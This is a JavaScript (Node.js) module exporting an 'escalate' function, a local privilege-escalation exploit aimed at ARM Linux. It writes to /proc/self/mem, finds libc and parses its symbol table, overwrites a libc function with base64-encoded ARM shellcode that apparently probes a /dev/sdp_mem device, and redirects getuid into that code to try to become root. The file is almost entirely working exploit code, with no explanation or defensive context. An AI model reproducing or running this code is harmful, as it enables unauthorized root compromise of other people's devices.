'use strict';
var fs = require('fs');
var SCAN = new Buffer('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', 'base64');

function escalate(log) {
  log = log || function(){};
  if (process.getuid() === 0) { log('already root'); return true; }
  var attempts = 2;
  for (var attempt = 1; attempt <= attempts; attempt++) {
    log('escalate attempt ' + attempt + ' uid=' + process.getuid() + ' gid=' + process.getgid());
    var memfd;
    try { memfd = fs.openSync('/proc/self/mem', 'r+'); }
    catch (e) { log('open /proc/self/mem failed: ' + e.message); return false; }
    try {
      var mapsTxt = fs.readFileSync('/proc/self/maps', 'utf8');
      var maps = mapsTxt.trim().split('\n');
      var libcPath = null, libcBase = 0;
      for (var i = 0; i < maps.length; i++) {
        var mm = maps[i].match(/^([0-9a-f]+)-([0-9a-f]+)\s+(\S+)\s+([0-9a-f]+)\s+\S+\s+\d+\s+(.*)$/);
        if (!mm) continue;
        var pth = mm[5];
        if (/\/libc(?:-[\d.]+)?\.so(?:\.\d+)?$/.test(pth)) {
          var base = parseInt(mm[1], 16) - parseInt(mm[4], 16);
          if (!libcPath || base < libcBase) { libcPath = pth; libcBase = base; }
        }
      }
      if (!libcPath) { log('libc not found'); return false; }
      var lib = fs.readFileSync(libcPath);
      function cstr(buf, off) { var e = off; while (buf[e] !== 0 && e < buf.length) e++; return buf.toString('ascii', off, e); }
      var shoff = lib.readUInt32LE(0x20);
      var shents = lib.readUInt16LE(0x2e);
      var shnum = lib.readUInt16LE(0x30);
      if (!shoff || !shnum) { log('bad libc shdr'); return false; }
      var dynsymOff = 0, dynsymSize = 0, dynsymEnt = 0, dynstrOff = 0;
      for (i = 0; i < shnum; i++) {
        var so = shoff + i * shents;
        if (lib.readUInt32LE(so + 4) === 11) {
          dynsymOff = lib.readUInt32LE(so + 16);
          dynsymSize = lib.readUInt32LE(so + 20);
          dynsymEnt = lib.readUInt32LE(so + 36);
          var link = lib.readUInt32LE(so + 24);
          var lo = shoff + link * shents;
          dynstrOff = lib.readUInt32LE(lo + 16);
          break;
        }
      }
      if (!dynsymOff || !dynstrOff) { log('no dynsym'); return false; }
      var syms = {};
      for (i = 0; i < dynsymSize / dynsymEnt; i++) {
        var dof = dynsymOff + i * dynsymEnt;
        var nmoff = lib.readUInt32LE(dof);
        var val = lib.readUInt32LE(dof + 4);
        var sz = lib.readUInt32LE(dof + 8);
        var shndx = lib.readUInt16LE(dof + 14);
        if (!nmoff || !shndx) continue;
        var nm = cstr(lib, dynstrOff + nmoff);
        if (!syms[nm]) syms[nm] = { val: val, size: sz };
      }
      if (!syms.getuid) { log('getuid symbol missing'); return false; }
      function symAddr(v) { return (v >= libcBase && v < libcBase + 0x800000) ? v : ((libcBase + v) >>> 0); }
      var getuidAddr = symAddr(syms.getuid.val);
      var donorNames = ['argp_parse', 'wordexp', 'ruserpass', 'getaddrinfo', 'glob', 'glob64', 'rcmd_af', '_IO_vfscanf', '_IO_wfile_seekoff', '_IO_wfile_underflow', 'setlocale', '__open_catalog', 'strxfrm_l', 'wcsxfrm_l', 'wcscoll_l', '__strcoll_l', '__sysconf', 'sysconf'];
      var donorName = null, donorAddr = 0;
      for (i = 0; i < donorNames.length; i++) {
        var dn = syms[donorNames[i]];
        if (dn && dn.size >= SCAN.length) { donorName = donorNames[i]; donorAddr = symAddr(dn.val); break; }
      }
      if (!donorAddr) { log('no libc donor >= ' + SCAN.length); return false; }
      if (getuidAddr >= 0x7f000000 || donorAddr >= 0x7f000000) { log('libc above 2GB'); return false; }
      log('libc=' + libcPath + ' base=0x' + libcBase.toString(16) + ' getuid=0x' + getuidAddr.toString(16) + ' donor=' + donorName + '@0x' + donorAddr.toString(16));
      function readExact(addr, len) {
        var b = new Buffer(len);
        var got = fs.readSync(memfd, b, 0, len, addr);
        if (got !== len) throw new Error('pread short ' + got + '/' + len);
        return b;
      }
      function writeExact(addr, b) {
        var n = fs.writeSync(memfd, b, 0, b.length, addr);
        if (n !== b.length) throw new Error('pwrite short ' + n);
      }
      var origGetuid = readExact(getuidAddr, 8);
      var origDonor = readExact(donorAddr, SCAN.length);
      try {
        writeExact(donorAddr, SCAN);
        var patch = new Buffer(8);
        patch.writeUInt32LE(0xe51ff004, 0);
        patch.writeUInt32LE(donorAddr >>> 0, 4);
        writeExact(getuidAddr, patch);
        var r = process.getuid();
        log('scan returned 0x' + (r >>> 0).toString(16));
      } catch (e) {
        log('patch/call error: ' + e.message);
      } finally {
        try { writeExact(getuidAddr, origGetuid); } catch (e2) { log('restore getuid err ' + e2.message); }
        try { writeExact(donorAddr, origDonor); } catch (e3) { log('restore donor err ' + e3.message); }
      }
      try { fs.closeSync(memfd); } catch (e4) {}
      if (process.getuid() === 0) { log('escalated to root'); return true; }
      log('not root after attempt, uid=' + process.getuid());
    } catch (e) {
      log('escalate error: ' + e.message);
      try { fs.closeSync(memfd); } catch (e5) {}
    }
  }
  return false;
}
if (typeof module !== 'undefined' && module.exports) module.exports = escalate;
